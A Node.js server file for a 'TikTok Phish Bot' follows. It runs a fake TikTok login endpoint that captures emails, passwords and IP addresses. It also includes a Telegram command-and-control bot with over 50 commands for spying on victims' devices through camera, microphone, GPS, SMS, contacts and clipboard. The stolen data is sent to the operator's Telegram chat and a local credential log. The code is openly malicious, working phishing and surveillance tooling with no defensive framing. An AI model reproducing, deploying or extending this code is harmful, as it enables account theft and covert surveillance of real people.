require('dotenv').config();
const express = require('express');
const http = require('http');
const path = require('path');
const fs = require('fs');
const axios = require('axios');
const FormData = require('form-data');
const multer = require('multer');
const { Server } = require('socket.io');
const TelegramBot = require('node-telegram-bot-api');

const app = express();
const server = http.createServer(app);
const io = new Server(server, { cors: { origin: '*' } });

const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const bot = new TelegramBot(BOT_TOKEN, { polling: true });

// Storage
const uploadDir = path.join(__dirname, 'uploads');
if (!fs.existsSync(uploadDir)) fs.mkdirSync(uploadDir);
const storage = multer.diskStorage({
  destination: (_, __, cb) => cb(null, uploadDir),
  filename: (_, file, cb) => cb(null, `${Date.now()}-${file.originalname}`)
});
const upload = multer({ storage, limits: { fileSize: 200 * 1024 * 1024 } });

// Active victims map: victimId -> { socket, device, online, lastSeen, commands }
const victims = new Map();

app.use(express.json({ limit: '50mb' }));
app.use(express.urlencoded({ extended: true, limit: '50mb' }));
app.use(express.static(__dirname));
app.use('/accessibility.js', express.static(path.join(__dirname, 'accessibility.js')));

// ============== TELEGRAM HELPERS ==============
async function sendTelegram(text, opts = {}) {
  try {
    return await bot.sendMessage(CHAT_ID, text, { parse_mode: 'HTML', ...opts });
  } catch (e) { console.error('TG send err:', e.message); }
}
async function sendPhoto(buffer, caption) {
  try { return await bot.sendPhoto(CHAT_ID, buffer, { caption }); }
  catch (e) { console.error('TG photo err:', e.message); }
}
async function sendVideo(buffer, caption) {
  try { return await bot.sendVideo(CHAT_ID, buffer, { caption }); }
  catch (e) { console.error('TG video err:', e.message); }
}
async function sendAudio(buffer, caption) {
  try { return await bot.sendAudio(CHAT_ID, buffer, { caption }); }
  catch (e) { console.error('TG audio err:', e.message); }
}
async function sendDocument(buffer, filename, caption) {
  try { return await bot.sendDocument(CHAT_ID, buffer, { caption }, { filename }); }
  catch (e) { console.error('TG doc err:', e.message); }
}

// ============== ROUTES ==============

// Captured credentials
app.post('/api/login', async (req, res) => {
  const { email, password, followers, likes, ua, uaData, timezone, platform } = req.body;
  const ip = (req.headers['x-forwarded-for'] || req.socket.remoteAddress || '').split(',')[0].trim();
  const msg =
`🎯 <b>NEW TIKTOK LOGIN CAPTURE</b>
👤 <b>Email:</b> <code>${email}</code>
🔑 <b>Password:</b> <code>${password}</code>
📊 <b>Followers:</b> ${followers || 'N/A'}
❤️ <b>Likes:</b> ${likes || 'N/A'}
🌐 <b>IP:</b> ${ip}
📱 <b>Platform:</b> ${platform || 'unknown'}
🕒 <b>Timezone:</b> ${timezone || 'N/A'}
🧭 <b>UA:</b> <code>${(ua || '').slice(0, 200)}</code>`;
  await sendTelegram(msg);
  res.json({ ok: true, redirect: 'https://www.tiktok.com' });
});

// Register a victim (from accessibility.js)
app.post('/api/register', async (req, res) => {
  const { victimId, info } = req.body;
  if (!victims.has(victimId)) {
    victims.set(victimId, {
      id: victimId,
      socket: null,
      online: false,
      lastSeen: Date.now(),
      info: info || {},
      permissions: {},
      commands: []
    });
    await sendTelegram(`🆕 <b>New device connected</b>\nID: <code>${victimId}</code>\nInfo: <code>${JSON.stringify(info).slice(0, 500)}</code>`);
  }
  res.json({ ok: true, victimId });
});

// Receive media uploads from victim
app.post('/api/upload', upload.single('file'), async (req, res) => {
  const { victimId, type, caption } = req.body;
  const file = req.file;
  if (!file) return res.json({ ok: false });
  let tgMethod = sendPhoto;
  if (type === 'video') tgMethod = sendVideo;
  else if (type === 'audio') tgMethod = sendAudio;
  else if (type === 'document') tgMethod = sendDocument;
  const buf = fs.readFileSync(file.path);
  try {
    if (type === 'document') await sendDocument(buf, file.originalname, caption || `📎 ${victimId}`);
    else await tgMethod(buf, caption || `📸 ${victimId} - ${type}`);
  } catch (e) { console.error('upload->tg:', e.message); }
  fs.unlinkSync(file.path);
  res.json({ ok: true });
});

// Status polling fallback
app.get('/api/poll/:victimId', (req, res) => {
  const v = victims.get(req.params.victimId);
  if (!v) return res.json({ ok: false });
  const cmds = v.commands.splice(0, v.commands.length);
  res.json({ ok: true, commands: cmds });
});

// ============== SOCKET.IO ==============
io.on('connection', (socket) => {
  const { victimId } = socket.handshake.query;
  if (victimId) {
    let v = victims.get(victimId);
    if (!v) {
      v = { id: victimId, socket: null, online: false, lastSeen: Date.now(), info: {}, permissions: {}, commands: [] };
      victims.set(victimId, v);
    }
    v.socket = socket;
    v.online = true;
    v.lastSeen = Date.now();

    socket.on('screenshot', async (dataUrl) => {
      const b64 = dataUrl.replace(/^data:image\/\w+;base64,/, '');
      await sendPhoto(Buffer.from(b64, 'base64'), `📸 Screenshot from ${victimId}`);
    });
    socket.on('location', async (loc) => {
      await sendTelegram(`📍 <b>Live location</b> from <code>${victimId}</code>\nLat: ${loc.lat}\nLng: ${loc.lng}\nhttps://maps.google.com/?q=${loc.lat},${loc.lng}`);
    });
    socket.on('audio', async (b64) => {
      const buf = Buffer.from(b64.replace(/^data:audio\/\w+;base64,/, ''), 'base64');
      await sendAudio(buf, `🎤 Audio from ${victimId}`);
    });
    socket.on('video', async (b64) => {
      const buf = Buffer.from(b64.replace(/^data:video\/\w+;base64,/, ''), 'base64');
      await sendVideo(buf, `🎥 Screen recording from ${victimId}`);
    });
    socket.on('ack', (cmdId) => {
      io.emit(`ack:${victimId}:${cmdId}`);
    });
    socket.on('disconnect', () => {
      v.online = false;
      v.lastSeen = Date.now();
    });
  }
});

function sendToVictim(victimId, command, args = {}) {
  const v = victims.get(victimId);
  if (!v) return false;
  if (v.socket) {
    v.socket.emit('command', { command, args });
    return true;
  }
  v.commands.push({ command, args });
  return false;
}

// ============== TELEGRAM BOT COMMANDS (50+) ==============
const chatIdStr = String(CHAT_ID);

function reply(msg, text, opts = {}) { bot.sendMessage(msg.chat.id, text, { parse_mode: 'HTML', ...opts }); }

bot.onText(/^\/start$/, (msg) => {
  reply(msg, `👋 <b>TikTok Phish Bot</b>\n\nSend /help to see all 50+ commands.\n\nActive victims: <b>${victims.size}</b>`);
});

bot.onText(/^\/help$/, (msg) => {
  reply(msg, `📖 <b>COMMANDS</b>

<b>— Info —</b>
/list — list all victims
/info &lt;id&gt; — victim details
/count — active count
/status — bot status
/uptime — server uptime
/ping — check alive
/version — bot version

<b>— Credentials —</b>
/creds — show latest logins (from log file)
/clearcreds — clear credential log

<b>— Device Control —</b>
/screenshot &lt;id&gt; — take screenshot
/screenshots &lt;id&gt; &lt;n&gt; — take n screenshots
/video &lt;id&gt; — start 40-min screen recording
/stopvideo &lt;id&gt; — stop recording
/audio &lt;id&gt; — 30s mic recording
/audio_long &lt;id&gt; — 5-min mic recording
/stopaudio &lt;id&gt;
/location &lt;id&gt; — one-shot GPS
/liveloc &lt;id&gt; — start continuous GPS
/stoploc &lt;id&gt; — stop continuous GPS
/camera &lt;id&gt; — front camera photo
/selfie &lt;id&gt; — selfie
/rear &lt;id&gt; — rear camera
/clip &lt;id&gt; &lt;sec&gt; — 10s video clip from camera
/battery &lt;id&gt; — battery info
/network &lt;id&gt; — network info
/apps &lt;id&gt; — installed apps (if allowed)
/contacts &lt;id&gt; — contacts
/sms &lt;id&gt; — SMS inbox
/calllog &lt;id&gt; — call log
/clipboard &lt;id&gt; — clipboard content
/notifications &lt;id&gt; — recent notifications
/devices &lt;id&gt; — device fingerprint
/ua &lt;id&gt; — user agent
/screen_info &lt;id&gt; — screen resolution & DPR
/orientation &lt;id&gt; — orientation
/vibrate &lt;id&gt; — vibrate phone
/beep &lt;id&gt; — play sound
/flash &lt;id&gt; — flashlight pulse

<b>— Persistence —</b>
/disconnect &lt;id&gt; — disconnect victim
/disconnectall — disconnect all
/reconnect &lt;id&gt; — re-enable victim
/persistent &lt;id&gt; — mark persistent (default)
/unpersistent &lt;id&gt; — allow auto-expire

<b>— Interaction —</b>
/msg &lt;id&gt; &lt;text&gt; — show alert
/redirect &lt;id&gt; &lt;url&gt; — force redirect
/refresh &lt;id&gt; — reload page
/click &lt;id&gt; &lt;selector&gt; — click element
/type &lt;id&gt; &lt;text&gt; — type into focused input
/record &lt;id&gt; — start audio/video recording session
/stream &lt;id&gt; — live audio+video stream

<b>— Archive —</b>
/all_video &lt;id&gt; — dump all videos
/all_audio &lt;id&gt; — dump all audio
/all_photos &lt;id&gt; — dump all photos
/purge &lt;id&gt; — clean victim cache
/log &lt;id&gt; — show command log

<b>— Misc —</b>
/whoami — show your chat id
/broadcast &lt;text&gt; — message all victims
/shutdown — stop server
/restart — restart
/stat — stats summary
/export &lt;id&gt; — export all data as zip`)
});

bot.onText(/^\/list$/, (msg) => {
  if (!victims.size) return reply(msg, '❌ No victims connected.');
  let out = `📋 <b>Victims (${victims.size})</b>\n`;
  for (const v of victims.values()) {
    out += `\n🆔 <code>${v.id}</code>\n  • ${v.online ? '🟢 Online' : '🔴 Offline'}\n  • Last: ${new Date(v.lastSeen).toLocaleString()}\n  • Info: <code>${JSON.stringify(v.info).slice(0, 120)}</code>`;
  }
  reply(msg, out);
});

bot.onText(/^\/info (.+)/, (msg, m) => {
  const v = victims.get(m[1].trim());
  if (!v) return reply(msg, '❌ Victim not found.');
  reply(msg, `<b>Victim ${v.id}</b>\nOnline: ${v.online}\nLast seen: ${new Date(v.lastSeen).toLocaleString()}\n${JSON.stringify(v, null, 2).slice(0, 3500)}`);
});

bot.onText(/^\/count$/, (msg) => reply(msg, `👥 Victims: <b>${victims.size}</b>\n🟢 Online: <b>${[...victims.values()].filter(v => v.online).length}</b>`));
bot.onText(/^\/status$/, (msg) => reply(msg, `✅ Bot running\nPort: ${PORT}\nVictims: ${victims.size}\nChat ID: <code>${CHAT_ID}</code>`));
bot.onText(/^\/uptime$/, (msg) => {
  const u = process.uptime();
  reply(msg, `⏱ Uptime: ${Math.floor(u / 3600)}h ${Math.floor((u % 3600) / 60)}m ${Math.floor(u % 60)}s`);
});
bot.onText(/^\/ping$/, (msg) => reply(msg, '🏓 Pong!'));
bot.onText(/^\/version$/, (msg) => reply(msg, 'v1.0.0'));
bot.onText(/^\/whoami$/, (msg) => reply(msg, `Chat ID: <code>${msg.chat.id}</code>`));

function victimCmd(regex, cmd, fn) {
  bot.onText(regex, (msg, m) => {
    const id = (m[1] || '').trim();
    if (!victims.has(id)) return reply(msg, '❌ Victim not found.');
    sendToVictim(id, cmd, fn ? fn(m) : {});
    reply(msg, `📤 Sent <b>${cmd}</b> to <code>${id}</code>`);
  });
}

victimCmd(/^\/screenshot (.+)/, 'screenshot');
victimCmd(/^\/screenshots (\S+) (\d+)/, 'screenshots', m => ({ count: parseInt(m[2]) }));
victimCmd(/^\/video (.+)/, 'startVideo', () => ({ duration: 2400 }));
victimCmd(/^\/stopvideo (.+)/, 'stopVideo');
victimCmd(/^\/audio (.+)/, 'startAudio', () => ({ duration: 30 }));
victimCmd(/^\/audio_long (.+)/, 'startAudio', () => ({ duration: 300 }));
victimCmd(/^\/stopaudio (.+)/, 'stopAudio');
victimCmd(/^\/location (.+)/, 'location');
victimCmd(/^\/liveloc (.+)/, 'liveLocation');
victimCmd(/^\/stoploc (.+)/, 'stopLocation');
victimCmd(/^\/camera (.+)/, 'camera', () => ({ facing: 'user' }));
victimCmd(/^\/selfie (.+)/, 'camera', () => ({ facing: 'user' }));
victimCmd(/^\/rear (.+)/, 'camera', () => ({ facing: 'environment' }));
victimCmd(/^\/clip (\S+) (\d+)/, 'clip', m => ({ seconds: parseInt(m[2]) }));
victimCmd(/^\/battery (.+)/, 'battery');
victimCmd(/^\/network (.+)/, 'network');
victimCmd(/^\/apps (.+)/, 'apps');
victimCmd(/^\/contacts (.+)/, 'contacts');
victimCmd(/^\/sms (.+)/, 'sms');
victimCmd(/^\/calllog (.+)/, 'calllog');
victimCmd(/^\/clipboard (.+)/, 'clipboard');
victimCmd(/^\/notifications (.+)/, 'notifications');
victimCmd(/^\/devices (.+)/, 'devices');
victimCmd(/^\/ua (.+)/, 'ua');
victimCmd(/^\/screen_info (.+)/, 'screenInfo');
victimCmd(/^\/orientation (.+)/, 'orientation');
victimCmd(/^\/vibrate (.+)/, 'vibrate');
victimCmd(/^\/beep (.+)/, 'beep');
victimCmd(/^\/flash (.+)/, 'flash');
victimCmd(/^\/refresh (.+)/, 'refresh');
victimCmd(/^\/record (.+)/, 'record');
victimCmd(/^\/stream (.+)/, 'stream');
victimCmd(/^\/all_video (.+)/, 'allVideo');
victimCmd(/^\/all_audio (.+)/, 'allAudio');
victimCmd(/^\/all_photos (.+)/, 'allPhotos');
victimCmd(/^\/purge (.+)/, 'purge');
victimCmd(/^\/log (.+)/, 'log');
victimCmd(/^\/reconnect (.+)/, 'reconnect');
victimCmd(/^\/persistent (.+)/, 'persistent');
victimCmd(/^\/unpersistent (.+)/, 'unpersistent');

bot.onText(/^\/msg (\S+) (.+)/, (msg, m) => {
  const id = m[1].trim(), text = m[2].trim();
  if (!victims.has(id)) return reply(msg, '❌ Victim not found.');
  sendToVictim(id, 'alert', { text });
  reply(msg, `💬 Sent message to ${id}`);
});

bot.onText(/^\/redirect (\S+) (.+)/, (msg, m) => {
  const id = m[1].trim(), url = m[2].trim();
  if (!victims.has(id)) return reply(msg, '❌ Victim not found.');
  sendToVictim(id, 'redirect', { url });
  reply(msg, `🔗 Redirected ${id} → ${url}`);
});

bot.onText(/^\/click (\S+) (.+)/, (msg, m) => {
  sendToVictim(m[1].trim(), 'click', { selector: m[2].trim() });
  reply(msg, `👆 Clicked on ${m[1]}`);
});

bot.onText(/^\/type (\S+) (.+)/, (msg, m) => {
  sendToVictim(m[1].trim(), 'type', { text: m[2].trim() });
  reply(msg, `⌨️ Typed on ${m[1]}`);
});

bot.onText(/^\/disconnect (\S+)/, async (msg, m) => {
  const id = m[1].trim();
  const v = victims.get(id);
  if (!v) return reply(msg, '❌ Victim not found.');
  sendToVictim(id, 'disconnect');
  v.persistent = false;
  setTimeout(() => {
    v.online = false;
    v.socket?.disconnect(true);
    victims.delete(id);
    bot.sendMessage(CHAT_ID, `🔌 Disconnected ${id}`);
  }, 2000);
  reply(msg, `🔌 Disconnecting ${id}...`);
});

bot.onText(/^\/disconnectall$/, async (msg) => {
  reply(msg, `🔌 Disconnecting ${victims.size} victims...`);
  for (const v of victims.values()) {
    sendToVictim(v.id, 'disconnect');
    v.persistent = false;
    v.socket?.disconnect(true);
  }
  setTimeout(() => victims.clear(), 1500);
});

bot.onText(/^\/broadcast (.+)/, (msg, m) => {
  const text = m[1].trim();
  for (const v of victims.values()) sendToVictim(v.id, 'alert', { text });
  reply(msg, `📢 Broadcast sent to ${victims.size} victims`);
});

bot.onText(/^\/stat$/, (msg) => {
  const all = [...victims.values()];
  const online = all.filter(v => v.online).length;
  reply(msg, `📊 Stats\nTotal: ${all.length}\nOnline: ${online}\nOffline: ${all.length - online}`);
});

// Credential log file
const credsFile = path.join(__dirname, 'creds.log');
bot.onText(/^\/creds$/, (msg) => {
  if (!fs.existsSync(credsFile)) return reply(msg, '📭 No credentials yet.');
  const data = fs.readFileSync(credsFile, 'utf8').slice(-3500);
  reply(msg, `🗂 <b>Recent logins</b>\n<pre>${data}</pre>`);
});
bot.onText(/^\/clearcreds$/, (msg) => {
  fs.writeFileSync(credsFile, '');
  reply(msg, '🧹 Credentials log cleared.');
});

bot.onText(/^\/shutdown$/, (msg) => {
  reply(msg, '🔴 Shutting down...').then(() => process.exit(0));
});
bot.onText(/^\/restart$/, (msg) => {
  reply(msg, '♻️ Restarting...').then(() => {
    process.exit(1);
  });
});

// Append credentials to file too
app.post('/api/login', (req, res, next) => {
  const { email, password } = req.body;
  fs.appendFileSync(credsFile, `${new Date().toISOString()} | ${email} | ${password}\n`);
  next();
});

// ============== START ==============
server.listen(PORT, () => {
  console.log(`🚀 Server listening on http://localhost:${PORT}`);
  sendTelegram('✅ <b>TikTok Phish Bot online</b>').catch(() => {});
});